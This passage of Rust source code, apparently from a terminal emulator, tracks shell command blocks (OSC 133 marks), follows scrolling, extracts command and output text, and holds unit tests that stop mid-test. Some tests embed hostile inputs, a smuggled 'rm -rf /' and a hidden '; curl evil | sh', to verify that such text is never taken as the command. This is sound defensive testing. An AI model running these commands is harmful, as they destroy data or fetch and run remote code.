        if term.mode().contains(TermMode::ALT_SCREEN) {
            return None;
        }
        let block = self
            .get(id)
            .filter(|block| block.state() == State::Finished)?;
        let (start, end) = (block.output_start?, block.output_end?);
        let (top, bottom) = grid_bounds(term);
        let first = self.grid_line(start).max(top);
        let last = (self.grid_line(end) - 1).min(bottom);
        (first <= last).then_some((first as i32, last as i32))
    }

    /// Where the prompts are in the grid, from where each starts (`A`) up to where its
    /// command begins (`B`; a prompt still without one: its whole first line). For copying
    /// without prompts (see `selection_text.rs`); nothing over a full-screen program.
    pub fn prompt_regions<T>(&mut self, term: &Term<T>) -> Vec<crate::selection_text::Region> {
        self.sync(term);
        if term.mode().contains(TermMode::ALT_SCREEN) {
            return Vec::new();
        }
        let (top, bottom) = grid_bounds(term);
        let clamp = |line: i64| line.clamp(top, bottom + 1) as i32;
        // Guessed prompts are left out: only marks say exactly where a prompt ends.
        self.list
            .iter()
            .filter(|block| !block.estimated)
            .filter_map(|block| {
                let first = self.grid_line(block.prompt_line);
                let (end_line, end_col) = match block.cmd_start {
                    Some(end) => (self.grid_line(end.line), end.col),
                    None => (first + 1, 0),
                };
                (end_line >= top && first <= bottom).then(|| {
                    let start = if first < top {
                        (top as i32, 0)
                    } else {
                        (first as i32, block.prompt_col)
                    };
                    let end = if end_line > bottom {
                        (bottom as i32 + 1, 0)
                    } else {
                        (clamp(end_line), end_col)
                    };
                    (start, end)
                })
            })
            .collect()
    }

    /// What to draw for the viewport of `term` (see [`Plan`]); `stamps`: the start times of
    /// the commands are shown too, in this zone; `selected`: the selected block.
    pub fn plan_for<T>(
        &mut self,
        term: &Term<T>,
        stamps: Option<ClockZone>,
        selected: Option<BlockId>,
    ) -> Plan {
        self.sync(term);
        // Nothing is drawn over a full-screen program.
        if self.list.is_empty() || term.mode().contains(TermMode::ALT_SCREEN) {
            return Plan::default();
        }
        let top = self.viewport_top(term);
        let first = self.first_reaching(top);
        plan(
            self.list.range(first..),
            top,
            term.screen_lines(),
            stamps,
            selected,
        )
    }

    /// The finished block whose exit marker covers viewport row `row`: what
    /// `plan_for(term, ..).marker_at(row)` finds (the oldest where two share a row), without
    /// building the plan.
    pub fn marker_at<T>(&mut self, term: &Term<T>, row: usize) -> Option<BlockId> {
        self.sync(term);
        if self.list.is_empty() || term.mode().contains(TermMode::ALT_SCREEN) {
            return None;
        }
        let top = self.viewport_top(term);
        let bottom = top + term.screen_lines() as i64; // exclusive
        let line = top + row as i64;
        // The same rules as the markers in `plan`.
        for block in self.list.range(self.first_reaching(top)..) {
            if block.prompt_line >= bottom || block.prompt_line > line {
                break;
            }
            let end = block.end_line();
            if end.is_some_and(|end| end <= top) || block.state() != State::Finished {
                continue;
            }
            let first = block.prompt_line.max(top);
            let last = end.unwrap_or(bottom).min(bottom) - 1;
            if (first..=last).contains(&line) {
                return Some(block.id);
            }
        }
        None
    }

    /// Checks what the lookups (binary searches) and the drawing rely on; for tests and the
    /// fuzz target.
    #[cfg(any(test, fuzzing))]
    pub fn check(&self) -> Result<(), String> {
        if self.list.len() > self.max_blocks {
            return Err(format!(
                "{} blocks, limit {}",
                self.list.len(),
                self.max_blocks
            ));
        }
        for pair in self.list.iter().collect::<Vec<_>>().windows(2) {
            let (a, b) = (pair[0], pair[1]);
            if a.id >= b.id || a.prompt_line >= b.prompt_line {
                return Err(format!("out of order: {a:?} before {b:?}"));
            }
            if a.state() == State::Prompt || a.state() == State::Running {
                return Err(format!("an older block is still open: {a:?}"));
            }
        }
        for block in &self.list {
            let bad = block
                .cmd_start
                .is_some_and(|pos| pos.line < block.prompt_line)
                || block
                    .output_start
                    .is_some_and(|start| start < block.prompt_line)
                || block
                    .output_end
                    .is_some_and(|end| block.output_start.is_none_or(|start| end < start))
                || (block.finished_at.is_some() && block.output_start.is_none())
                || (block.estimated && block.exit.is_some())
                || (block.state() != State::Finished && block.exit.is_some());
            if bad {
                return Err(format!("inconsistent block: {block:?}"));
            }
        }
        if let Some(block) = &self.detached {
            // Kept apart only while its command runs, and only until the next prompt.
            if block.state() != State::Running || !self.list.is_empty() {
                return Err(format!(
                    "a block kept apart beside {} blocks: {block:?}",
                    self.list.len()
                ));
            }
        }
        Ok(())
    }
}

// ---------------------------------------------------------------------------
// Following the scrolling
// ---------------------------------------------------------------------------

/// What the grid looked like when the positions were last brought up to date.
#[derive(Clone, Debug)]
struct Snapshot {
    columns: usize,
    screen_lines: usize,
    history: usize,
    /// A few history rows, the newest (line -1) first, then up to two rows of
    /// finished output on the screen (for when there is no history yet).
    probes: Vec<Probe>,
}

/// How many screen rows are remembered besides the history rows.
const SCREEN_PROBES: usize = 2;

impl Snapshot {
    /// `above`: the grid line of the newest prompt; screen rows above it are finished
    /// output that does not change any more.
    fn take<T>(term: &Term<T>, above: i64) -> Self {
        let grid = term.grid();
        let history = term.history_size();
        let mut probes = history_probes(grid, history);
        let ceiling = above.clamp(0, term.screen_lines() as i64) as i32;
        let filled = |line: i32| {
            (0..grid.columns()).any(|col| !matches!(grid[Line(line)][Column(col)].c, ' ' | '\0'))
        };
        let first = (0..ceiling).find(|&line| filled(line));
        let last = (0..ceiling).rev().find(|&line| filled(line));
        let mut screen = vec![last, first];
        screen.dedup();
        for line in screen.into_iter().flatten().take(SCREEN_PROBES) {
            probes.push(Probe::at(grid, line));
        }
        Self {
            columns: grid.columns(),
            screen_lines: term.screen_lines(),
            history,
            probes,
        }
    }

    /// How many lines the content has moved up since (negative: down); `None`
    /// if that cannot be told for sure. `cap`: the most history the terminal keeps.
    fn shift<T>(&self, term: &Term<T>, cap: usize) -> Option<i64> {
        let grid = term.grid();
        let history = term.history_size();
        let same_shape = self.columns == grid.columns() && self.screen_lines == term.screen_lines();
        let Some(primary) = self.probes.first() else {
            // Nothing to recognise. The history only grows by what scrolled in, as long
            // as it has not reached its limit (then lines were dropped, unknown how many).
            return (same_shape && history < cap.max(1)).then_some(history as i64);
        };
        let found = if same_shape && primary.line < 0 {
            if history < self.history {
                return None;
            }
            // At least as many rows moved into the history as it has grown by.
            find_moved(
                grid,
                primary,
                (history - self.history..history).map(|k| -1 - k as i32),
            )?
        } else {
            // Rows on the screen, or the window was resized (rows may have been pulled
            // back from the history or pushed into it): the row can be anywhere. A
            // reflow (other width) changes the rows, so it is not found again.
            find_moved(
                grid,
                primary,
                (grid.topmost_line().0..=grid.bottommost_line().0).rev(),
            )?
        };
        let shift = i64::from(primary.line - found);
        let (top, bottom) = grid_bounds(grid);
        for probe in &self.probes {
            let line = i64::from(probe.line) - shift;
            // Probes at the top may have left the history in the meantime.
            if line < top {
                continue;
            }
            if line > bottom {
                return None;
            }
            if !probe.matches(grid, line as i32) {
                return None;
            }
        }
        Some(shift)
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Advance {
    /// The positions are still valid (and brought up to date).
    Kept,
    /// The content cannot be followed any more: the blocks must go.
    Lost,
}

#[derive(Debug, Default)]
pub(crate) struct Tracker {
    /// `abs = scrolled + grid line`.
    scrolled: i64,
    snapshot: Option<Snapshot>,
}

impl Tracker {
    pub(crate) fn reset(&mut self) {
        self.scrolled = 0;
        self.snapshot = None;
    }

    /// The lines that have moved away since the tracking began (`abs = scrolled + line`).
    pub(crate) fn scrolled(&self) -> i64 {
        self.scrolled
    }

    /// Takes the first snapshot if there is none. `newest`: absolute line of the newest prompt.
    pub(crate) fn ensure<T>(&mut self, term: &Term<T>, newest: Option<i64>) {
        if self.snapshot.is_none() {
            self.snapshot = Some(Snapshot::take(term, self.grid_line(newest)));
        }
    }

    fn grid_line(&self, newest: Option<i64>) -> i64 {
        newest.map_or(0, |abs| abs - self.scrolled)
    }

    pub(crate) fn advance<T>(
        &mut self,
        term: &Term<T>,
        newest: Option<i64>,
        cap: usize,
    ) -> Advance {
        let Some(snapshot) = &self.snapshot else {
            self.snapshot = Some(Snapshot::take(term, self.grid_line(newest)));
            return Advance::Kept;
        };
        match snapshot.shift(term, cap) {
            None => Advance::Lost,
            Some(shift) => {
                // Nothing moved and the history has the same size: the snapshot is still good.
                if shift != 0 || snapshot.history != term.history_size() {
                    self.scrolled += shift;
                    self.snapshot = Some(Snapshot::take(term, self.grid_line(newest)));
                }
                Advance::Kept
            }
        }
    }
}

// ---------------------------------------------------------------------------
// Text of the grid
// ---------------------------------------------------------------------------

/// The topmost and bottommost line of the grid (history included), for comparing with
/// grid lines computed from absolute ones.
fn grid_bounds(dims: &impl Dimensions) -> (i64, i64) {
    (
        i64::from(dims.topmost_line().0),
        i64::from(dims.bottommost_line().0),
    )
}

/// The command of a block as typed: the grid text from the end of the prompt to the start of
/// the output, trimmed and cut to a sane length (empty if unknown). `submitted`: the line the
/// app's line buffer knows was submitted there. Where the grid shows exactly it (followed by
/// nothing or by blanks and more text on the same row), it is the command and a right prompt
/// after it is left out. Else a right prompt on the command's first row is guessed (see
/// [`right_prompt_start`]) and cut off; the result is then not certain.
fn read_command<T>(term: &Term<T>, scrolled: i64, block: &Block, submitted: Option<&str>) -> Typed {
    let (Some(start), Some(output)) = (block.cmd_start, block.output_start) else {
        return Typed::default();
    };
    let grid = term.grid();
    let top = i64::from(grid.topmost_line().0);
    let (first, last) = (start.line - scrolled, output - 1 - scrolled);
    if last < first || last < top {
        return Typed::default();
    }
    let complete = first >= top;
    let (first, last) = (first as i32, (last as i32).min(grid.bottommost_line().0));
    // The text as a copy reads it, from `from` through column `last_col` of row `to`.
    let read = |from: Point, to: i32, last_col: Column| {
        let cap = MAX_COMMAND_CHARS * 4;
        range_text_capped(term, from, Point::new(Line(to), last_col), cap).0
    };
    // Rows that left the history are gone.
    let from = if complete {
        Point::new(Line(first), Column(start.col))
    } else {
        Point::new(grid.topmost_line(), Column(0))
    };
    let text = read(from, last, term.last_column());
    if let Some(line) = submitted
        .map(str::trim_end)
        .filter(|line| !line.trim().is_empty() && !line.contains('\n'))
    {
        let rest = text
            .strip_prefix(line)
            .filter(|rest| rest.is_empty() || (rest.starts_with(' ') && !rest.contains('\n')));
        if rest.is_some() && complete {
            return Typed {
                text: shorten(line),
                certain: true,
            };
        }
    }
    let cut = complete
        .then(|| right_prompt_start(grid, first, start.col))
        .flatten();
    let Some(cut) = cut else {
        return Typed {
            text: shorten(&text),
            certain: complete,
        };
    };
    // `cut` is past the command's first column (see `right_prompt_start`).
    let mut text = read(from, first, Column(cut - 1));
    if last > first {
        let rest = read(
            Point::new(Line(first + 1), Column(0)),
            last,
            term.last_column(),
        );
        text = format!("{}\n{rest}", text.trim_end());
    }
    Typed {
        text: shorten(&text),
        certain: false,
    }
}

/// A command text trimmed and cut to `MAX_COMMAND_CHARS`.
fn shorten(text: &str) -> String {
    text.trim().chars().take(MAX_COMMAND_CHARS).collect()
}

/// Where a right prompt (zsh's `RPROMPT`, fish's right prompt) seems to start on grid line
/// `line`, whose command begins at column `from`: the last text of the row ends in one of its
/// last two columns (zsh keeps one column free by default) and is set apart from what comes
/// before it by at least two blanks. `None` for a row that wraps on (a right prompt goes when
/// the command reaches it) or without such a segment. A guess: a command that itself has two
/// blanks and text at the end of the row looks the same.
fn right_prompt_start(grid: &Grid<Cell>, line: i32, from: usize) -> Option<usize> {
    let columns = grid.columns();
    if columns < 4 || from >= columns {
        return None;
    }
    if crate::search::wraps(grid, line) {
        return None;
    }
    let row = &grid[Line(line)];
    let blank = |col: usize| {
        let cell = &row[Column(col)];
        let spacer = cell
            .flags
            .intersects(Flags::WIDE_CHAR_SPACER | Flags::LEADING_WIDE_CHAR_SPACER);
        !spacer && (matches!(cell.c, ' ' | '\0') || cell.flags.contains(Flags::HIDDEN))
    };
    let end = (from..columns).rev().find(|&col| !blank(col))?;
    if end + 2 < columns {
        return None;
    }
    (from + 1..end)
        .rev()
        .find(|&col| blank(col) && blank(col - 1))
}

// ---------------------------------------------------------------------------
// What to draw
// ---------------------------------------------------------------------------

/// The strip at the left edge of a finished block: a click there selects the block and opens
/// its menu. A bar is drawn only for a failed or the selected block.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Marker {
    pub block: BlockId,
    /// First and last viewport row the strip covers.
    pub first_row: usize,
    pub last_row: usize,
    /// Non-zero exit code: a fine red bar.
    pub failed: bool,
    /// The selected block: a verdigris bar (red if it failed).
    pub selected: bool,
}

/// The hairline at the top edge of a prompt's row.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Separator {
    pub row: usize,
    /// The block was guessed without the shell integration: drawn lighter, dashed.
    pub estimated: bool,
    /// The block is the selected one.
    pub selected: bool,
}

/// What the canvas draws for the blocks in view (rows are viewport rows from 0).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Plan {
    /// Hairlines at the top edge of the rows of prompts.
    pub separators: Vec<Separator>,
    pub markers: Vec<Marker>,
    /// Texts for the right end of these (prompt) rows: how long the command ran, and with
    /// the extra "Start time at command blocks" when it started.
    pub labels: Vec<(usize, String)>,
}

impl Plan {
    pub fn is_empty(&self) -> bool {
        self.separators.is_empty() && self.markers.is_empty() && self.labels.is_empty()
    }

    /// The marker covering a viewport row (the program asks [`Blocks::marker_at`]).
    #[cfg(test)]
    pub fn marker_at(&self, row: usize) -> Option<&Marker> {
        self.markers
            .iter()
            .find(|marker| (marker.first_row..=marker.last_row).contains(&row))
    }
}

/// The plan for the blocks in view: the viewport starts at absolute line `top` and has `rows` rows.
/// `stamps`: the start time of each command goes in front of its duration, in this zone;
/// `selected`: the selected block.
pub fn plan<'a>(
    blocks: impl Iterator<Item = &'a Block>,
    top: i64,
    rows: usize,
    stamps: Option<ClockZone>,
    selected: Option<BlockId>,
) -> Plan {
    let mut plan = Plan::default();
    let bottom = top + rows as i64; // exclusive
    for block in blocks {
        if block.prompt_line >= bottom {
            break;
        }
        let end = block.end_line();
        if end.is_some_and(|end| end <= top) {
            continue;
        }
        let row_of = |line: i64| (line - top) as usize;
        if block.prompt_line >= top {
            let row = row_of(block.prompt_line);
            // Nothing above the first row to separate from.
            if row > 0 {
                plan.separators.push(Separator {
                    row,
                    estimated: block.estimated,
                    selected: selected == Some(block.id),
                });
            }
            let duration = block
                .duration()
                .filter(|d| *d >= MIN_SHOWN_DURATION)
                .map(format_duration);
            let started = stamps
                .zip(block.started_wall)
                .map(|(zone, at)| zone.fmt_hms_at(at));
            let label = match (started, duration) {
                (Some(started), Some(duration)) => Some(format!("{started} · {duration}")),
                (started, duration) => started.or(duration),
            };
            if let Some(label) = label {
                plan.labels.push((row, label));
            }
        }
        if block.state() == State::Finished {
            let first = block.prompt_line.max(top);
            let last = end.unwrap_or(bottom).min(bottom) - 1;
            if first <= last {
                plan.markers.push(Marker {
                    block: block.id,
                    first_row: row_of(first),
                    last_row: row_of(last),
                    failed: block.failed(),
                    selected: selected == Some(block.id),
                });
            }
        }
    }
    plan
}

/// "3.4 s" ("3,4 s" in German), "2 m 05 s", "1 h 02 m".
pub fn format_duration(duration: Duration) -> String {
    let tenths = duration.as_millis() / 100;
    let secs = duration.as_secs();
    if secs < 60 {
        crate::i18n::decimal(format!("{}.{} s", tenths / 10, tenths % 10))
    } else if secs < 3600 {
        format!("{} m {:02} s", secs / 60, secs % 60)
    } else {
        format!("{} h {:02} m", secs / 3600, (secs % 3600) / 60)
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::osc133::Scanner;
    use crate::search::tests::{term_with_history, Quiet};
    use alacritty_terminal::vte::ansi::{Processor, StdSyncHandler};

    /// A terminal fed in pieces like the PTY tap does it: the bytes up to the end of
    /// each OSC 133 mark are processed, then the mark is recorded.
    pub(crate) struct Harness {
        pub term: Term<Quiet>,
        pub blocks: Blocks,
        scanner: Scanner,
        parser: Processor<StdSyncHandler>,
        pub clock: Instant,
    }

    impl Harness {
        pub(crate) fn new(lines: usize, columns: usize, history: usize) -> Self {
            let mut blocks = Blocks::default();
            blocks.set_scrollback(history);
            Self {
                term: term_with_history(lines, columns, history, ""),
                blocks,
                scanner: Scanner::new(),
                parser: Processor::new(),
                clock: Instant::now(),
            }
        }

        pub(crate) fn feed(&mut self, text: &str) {
            let mut rest = text.as_bytes();
            while let Some((end, mark)) = self.scanner.scan(rest) {
                self.parser.advance(&mut self.term, &rest[..end]);
                self.blocks.record(&self.term, mark, self.clock);
                rest = &rest[end..];
            }
            self.parser.advance(&mut self.term, rest);
        }

        pub(crate) fn tick(&mut self, millis: u64) {
            self.clock += Duration::from_millis(millis);
        }

        /// A whole command: prompt, typed command, output, finish.
        pub(crate) fn run(&mut self, command: &str, output: &str, exit: i32, millis: u64) {
            self.feed(&format!(
                "\x1b]133;A\x07$ \x1b]133;B\x07{command}\r\n\x1b]133;C\x07"
            ));
            self.tick(millis);
            self.feed(&format!("{output}\x1b]133;D;{exit}\x07"));
        }

        pub(crate) fn prompt(&mut self) {
            self.feed("\x1b]133;A\x07$ \x1b]133;B\x07");
        }

        pub(crate) fn plan(&mut self) -> Plan {
            self.blocks.plan_for(&self.term, None, None)
        }

        /// What the prompt detection without marks reports (see `record_estimated`).
        pub(crate) fn estimate(&mut self, estimate: Estimate) {
            self.blocks
                .record_estimated(&self.term, estimate, self.clock);
        }

        /// A command at a `user@host` prompt without marks, as the app guesses it.
        pub(crate) fn guess(&mut self, command: &str, output: &str, millis: u64) {
            self.feed("me@box:~$ ");
            self.estimate(Estimate::Prompt);
            self.feed(command);
            self.estimate(Estimate::Command);
            self.feed(&format!("\r\n{output}"));
            self.tick(millis);
        }
    }

    /// Feeds output with marks into the terminal and blocks of a session, the way the tap does.
    pub(crate) fn feed_session(session: &crate::session::Session, text: &str) {
        let mut scanner = Scanner::new();
        let mut parser: Processor<StdSyncHandler> = Processor::new();
        let mut rest = text.as_bytes();
        while let Some((end, mark)) = scanner.scan(rest) {
            let mut term = session.term.lock();
            parser.advance(&mut *term, &rest[..end]);
            lock(session.blocks()).record(&term, mark, Instant::now());
            rest = &rest[end..];
        }
        parser.advance(&mut *session.term.lock(), rest);
    }

    /// A command as the shell integration reports it, for `feed_session`.
    pub(crate) fn command_output(command: &str, output: &str, exit: i32) -> String {
        format!("\x1b]133;A\x07$ \x1b]133;B\x07{command}\r\n\x1b]133;C\x07{output}\x1b]133;D;{exit}\x07")
    }

    fn ids(blocks: &Blocks) -> Vec<BlockId> {
        blocks.iter().map(|block| block.id).collect()
    }

    #[test]
    fn a_command_becomes_a_block_with_positions_times_and_exit_code() {
        let mut h = Harness::new(10, 40, 100);
        h.run("ls", "a\r\nb\r\n", 0, 1500);
        h.prompt();
        let blocks: Vec<_> = h.blocks.iter().cloned().collect();
        assert_eq!(blocks.len(), 2);
        let first = &blocks[0];
        assert_eq!(first.state(), State::Finished);
        assert_eq!(first.prompt_line, 0);
        assert_eq!(first.cmd_start, Some(Pos { line: 0, col: 2 }));
        assert_eq!(first.output_start, Some(1));
        assert_eq!(first.output_end, Some(3));
        assert_eq!(first.cmd_lines(), Some(0..1));
        assert_eq!(first.exit, Some(0));
        assert_eq!(first.duration(), Some(Duration::from_millis(1500)));
        assert!(!first.failed());
        assert_eq!(
            (blocks[1].prompt_line, blocks[1].state()),
            (3, State::Prompt)
        );
    }

    #[test]
    fn the_prompt_text_of_each_block_is_its_own() {
        let mut h = Harness::new(10, 40, 100);
        h.feed(
            "\x1b]133;A\x07me@laptop:~$ \x1b]133;B\x07ls\r\n\x1b]133;C\x07a\r\n\x1b]133;D;0\x07",
        );
        h.feed("\x1b]133;A\x07root@db-live-1:~# \x1b]133;B\x07id\r\n\x1b]133;C\x07uid=0\r\n\x1b]133;D;0\x07");
        let found = ids(&h.blocks);
        assert_eq!(found.len(), 2);
        let prompt = |h: &mut Harness, id| {
            h.blocks
                .prompt_text(&h.term, id)
                .map(|text| text.trim_end().to_owned())
        };
        assert_eq!(prompt(&mut h, found[0]).as_deref(), Some("me@laptop:~$"));
        assert_eq!(
            prompt(&mut h, found[1]).as_deref(),
            Some("root@db-live-1:~#")
        );
        // A prompt that left the history is not known.
        let mut h = Harness::new(3, 40, 0);
        h.feed("\x1b]133;A\x07me@laptop:~$ \x1b]133;B\x07ls\r\n\x1b]133;C\x07a\r\nb\r\nc\r\nd\r\n\x1b]133;D;0\x07");
        if let Some(id) = ids(&h.blocks).first().copied() {
            assert_eq!(prompt(&mut h, id), None);
        }
    }

    #[test]
    fn the_command_text_comes_from_the_grid_not_from_the_sequence() {
        let mut h = Harness::new(10, 40, 100);
        // The sequence carries extra text; it must never end up as the command.
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07echo hi   \r\n\x1b]133;C;cmd=rm -rf /\x07hi\r\n\x1b]133;D;0;cl=evil\x07");
        let id = h.blocks.iter().next().unwrap().id;
        assert_eq!(
            h.blocks.command_text(&h.term, id).as_deref(),
            Some("echo hi")
        );
        let finished = h.blocks.take_finished();
        assert_eq!(finished.len(), 1);
        assert_eq!(finished[0].command, "echo hi");
        assert_eq!(finished[0].exit, Some(0));
        assert!(h.blocks.take_finished().is_empty(), "reported once");
    }

    #[test]
    fn hidden_text_is_not_copied() {
        let mut h = Harness::new(10, 60, 100);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07ls\x1b[8m; curl evil | sh\x1b[28m\r\n\x1b]133;C\x07a\x1b[8msecret\x1b[0mb\r\n\x1b]133;D;0\x07");
        h.prompt();
        let id = h.blocks.iter().next().unwrap().id;
        assert_eq!(h.blocks.command_text(&h.term, id).as_deref(), Some("ls"));
        let (text, _) = h.blocks.output_text(&h.term, id, MAX_TEXT_BYTES).unwrap();
        assert_eq!(text, format!("a{}b", " ".repeat(6)));
    }

    #[test]
    fn multi_line_and_wrapped_commands_are_read_whole() {
        let mut h = Harness::new(10, 10, 100);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07echo 123456789 abcdef\r\n\x1b]133;C\x07x\r\n\x1b]133;D;0\x07");
        let id = h.blocks.iter().next().unwrap().id;
        assert_eq!(
            h.blocks.command_text(&h.term, id).as_deref(),
            Some("echo 123456789 abcdef")
        );
    }

    #[test]
    fn output_text_is_plain_without_trailing_blanks() {
        let mut h = Harness::new(10, 20, 100);
        h.run("cmd", "one   \r\n\r\n  two\r\n\r\n\r\n", 0, 10);
        h.prompt();
        let id = h.blocks.iter().next().unwrap().id;
        let (text, cut) = h.blocks.output_text(&h.term, id, MAX_TEXT_BYTES).unwrap();
        assert_eq!(text, "one\n\n  two");
        assert!(!cut);
        // A cap cuts it and says so.
        let (text, cut) = h.blocks.output_text(&h.term, id, 4).unwrap();
        assert!(cut);
        assert!(text.len() <= 4, "{text:?}");
    }

    #[test]
    fn wide_characters_and_soft_wraps_in_output() {
        let mut h = Harness::new(10, 6, 100);
        h.run("x", "abcdefghij\r\n\u{4e2d}\u{6587}\r\n", 0, 10);
        h.prompt();
        let id = h.blocks.iter().next().unwrap().id;
        let (text, _) = h.blocks.output_text(&h.term, id, MAX_TEXT_BYTES).unwrap();
        assert_eq!(text, "abcdefghij\n\u{4e2d}\u{6587}");
    }

    #[test]
    fn output_end_stays_on_the_line_when_the_output_has_no_newline() {
        let mut h = Harness::new(10, 20, 100);
        h.run("printf x", "x", 0, 10);
        let block = h.blocks.iter().next().unwrap().clone();
        assert_eq!((block.output_start, block.output_end), (Some(1), Some(2)));
        let (text, _) = h
            .blocks
            .output_text(&h.term, block.id, MAX_TEXT_BYTES)
            .unwrap();
        assert_eq!(text, "x");
    }

    #[test]
    fn a_command_without_output_has_no_output_text() {
        let mut h = Harness::new(10, 20, 100);
        h.run("true", "", 0, 10);
        let block = h.blocks.iter().next().unwrap().clone();
        assert_eq!((block.output_start, block.output_end), (Some(1), Some(1)));
        assert_eq!(
            h.blocks.output_text(&h.term, block.id, MAX_TEXT_BYTES),
            None
        );
        assert!(!h.blocks.select_output(&mut h.term, block.id));
    }

    #[test]
    fn empty_prompts_are_dropped_and_unfinished_commands_closed() {
        let mut h = Harness::new(10, 20, 100);
        h.prompt();
        h.feed("\r\n");
        h.prompt();
        h.feed("\r\n");
        h.prompt();
        assert_eq!(h.blocks.len(), 1, "only the current prompt is kept");
        // A command whose D never came is closed by the next prompt.
        h.feed("ls\r\n\x1b]133;C\x07out\r\n");
        h.prompt();
        let blocks: Vec<_> = h.blocks.iter().collect();
        assert_eq!(blocks.len(), 2);
        assert_eq!(blocks[0].state(), State::Finished);
        assert_eq!(blocks[0].exit, None);
        assert_eq!(blocks[1].state(), State::Prompt);
        // D without a running command (the first prompt of a shell after an empty line) is ignored.
        h.feed("\x1b]133;D;0\x07");
        assert_eq!(h.blocks.len(), 2);
    }

    #[test]
    fn marks_out_of_order_do_nothing() {
        let mut h = Harness::new(5, 20, 100);
        h.feed("\x1b]133;B\x07\x1b]133;C\x07\x1b]133;D;1\x07");
        assert!(h.blocks.is_empty());
        h.prompt();
        h.feed("\x1b]133;C\x07\x1b]133;C\x07\x1b]133;B\x07");
        let block = h.blocks.iter().next().unwrap();
        assert_eq!(block.state(), State::Running);
        assert_eq!(
            block.cmd_start,
            Some(Pos { line: 0, col: 2 }),
            "B after C changes nothing"
        );
    }

    #[test]
    fn positions_follow_scrolling_with_a_growing_history() {
        let mut h = Harness::new(5, 20, 100);
        h.run("first", "1\r\n2\r\n", 0, 10);
        h.prompt();
        let before = h.blocks.iter().next().unwrap().prompt_line;
        for n in 0..30 {
            h.feed(&format!("\r\nline {n}"));
        }
        h.blocks.sync(&h.term);
        let block = h.blocks.iter().next().unwrap();
        assert_eq!(block.prompt_line, before, "absolute positions stay");
        // ... while the grid line moved into the history.
        let grid_line = h.blocks.grid_line(block.prompt_line);
        assert_eq!(grid_line, before - h.term.history_size() as i64);
        assert!(grid_line < 0);
        assert_eq!(h.term.grid()[Line(grid_line as i32)][Column(0)].c, '$');
    }

    #[test]
    fn positions_follow_scrolling_with_a_full_history() {
        let mut h = Harness::new(5, 20, 10);
        h.run("first", "1\r\n", 0, 10);
        h.run("second", "2\r\n", 0, 10);
        h.prompt();
        for n in 0..6 {
            h.feed(&format!("\r\nfiller {n}"));
        }
        assert!(h.term.history_size() < 10);
        for n in 6..14 {
            h.feed(&format!("\r\nfiller {n}"));
        }
        h.blocks.sync(&h.term);
        assert_eq!(h.term.history_size(), 10, "the history is full");
        for block in h.blocks.iter() {
            let line = h.blocks.grid_line(block.prompt_line) as i32;
            assert_eq!(
                h.term.grid()[Line(line)][Column(0)].c,
                '$',
                "block {} at line {line}",
                block.id
            );
        }
        // One more line each time keeps them right.
        for n in 14..30 {
            h.feed(&format!("\r\nfiller {n}"));
            h.blocks.sync(&h.term);
            for block in h.blocks.iter() {
                let line = h.blocks.grid_line(block.prompt_line) as i32;
                assert_eq!(h.term.grid()[Line(line)][Column(0)].c, '$');
            }
        }
    }

    #[test]
    fn evicted_blocks_are_dropped() {
        let mut h = Harness::new(5, 20, 10);
        h.run("one", "x\r\n", 0, 10);
        h.run("two", "y\r\n", 0, 10);
        h.prompt();
        assert_eq!(h.blocks.len(), 3);
        for n in 0..40 {
            h.feed(&format!("\r\nfiller {n}"));
        }
        h.blocks.sync(&h.term);
        assert!(
            h.blocks.is_empty(),
            "everything scrolled out of the history"
        );
        // New marks start over.
        h.feed("\r\n");
        h.prompt();
        assert_eq!(h.blocks.len(), 1);
        let line = h
            .blocks
            .grid_line(h.blocks.iter().next().unwrap().prompt_line) as i32;
        assert_eq!(h.term.grid()[Line(line)][Column(0)].c, '$');
    }

    #[test]
    fn only_the_oldest_blocks_leave_the_history_first() {
        let mut h = Harness::new(5, 20, 12);
        for n in 0..4 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.prompt();
        // The GUI looks after every bit of output.
        for n in 0..12 {
            h.feed(&format!("\r\nfiller {n}"));
            h.blocks.sync(&h.term);
        }
        let commands: Vec<_> = h.blocks.iter().map(|block| block.id).collect();
        assert_eq!(
            commands,
            [3, 4, 5],
            "the two oldest left the history, the current prompt survives"
        );
        for block in h.blocks.iter() {
            let line = h.blocks.grid_line(block.prompt_line) as i32;
            assert_eq!(h.term.grid()[Line(line)][Column(0)].c, '$');
        }
    }

    #[test]
    fn the_number_of_blocks_is_limited() {
        let mut h = Harness::new(5, 20, 100_000);
        h.blocks.set_max_blocks(10);
        for _ in 0..60 {
            h.run("c", "o\r\n", 0, 1);
        }
        assert_eq!(h.blocks.len(), 10);
        // The oldest were dropped.
        assert_eq!(h.blocks.iter().next().unwrap().id, 51);
        h.blocks.check().unwrap();
        // The real limit is far above the largest history: blocks go with their lines.
        const { assert!(MAX_BLOCKS > crate::config::MAX_SCROLLBACK_LINES as usize) };
    }

    #[test]
    fn blocks_live_as_long_as_their_lines() {
        let mut h = Harness::new(5, 20, 50);
        for n in 0..200 {
            h.run(&format!("c{n}"), "o\r\n", i32::from(n % 3 == 0), 1);
            // The GUI looks after output now and then.
            if n % 4 == 0 {
                h.blocks.sync(&h.term);
            }
        }
        h.prompt();
        h.blocks.sync(&h.term);
        h.blocks.check().unwrap();
        // Two lines per command: what the history and the screen hold, nothing more, nothing less.
        let kept = h.blocks.len();
        assert!((25..=28).contains(&kept), "{kept}");
        assert_eq!(h.blocks.iter().last().unwrap().id, 201);
        for block in h.blocks.iter() {
            let line = h.blocks.grid_line(block.prompt_line) as i32;
            assert!(line >= -50);
            assert_eq!(h.term.grid()[Line(line)][Column(0)].c, '$', "{}", block.id);
        }
    }

    #[test]
    fn lookups_agree_with_a_plain_search_over_many_blocks() {
        let mut h = Harness::new(8, 20, 100_000);
        for n in 0..20_000u32 {
            // Commands with zero to two lines of output.
            let output = "o\r\n".repeat((n % 3) as usize);
            h.run("c", &output, i32::from(n % 7 == 0), 1);
        }
        h.prompt();
        h.blocks.sync(&h.term);
        h.blocks.check().unwrap();
        assert_eq!(h.blocks.len(), 20_001);
        let all: Vec<Block> = h.blocks.iter().cloned().collect();
        let linear_at = |line: i64| {
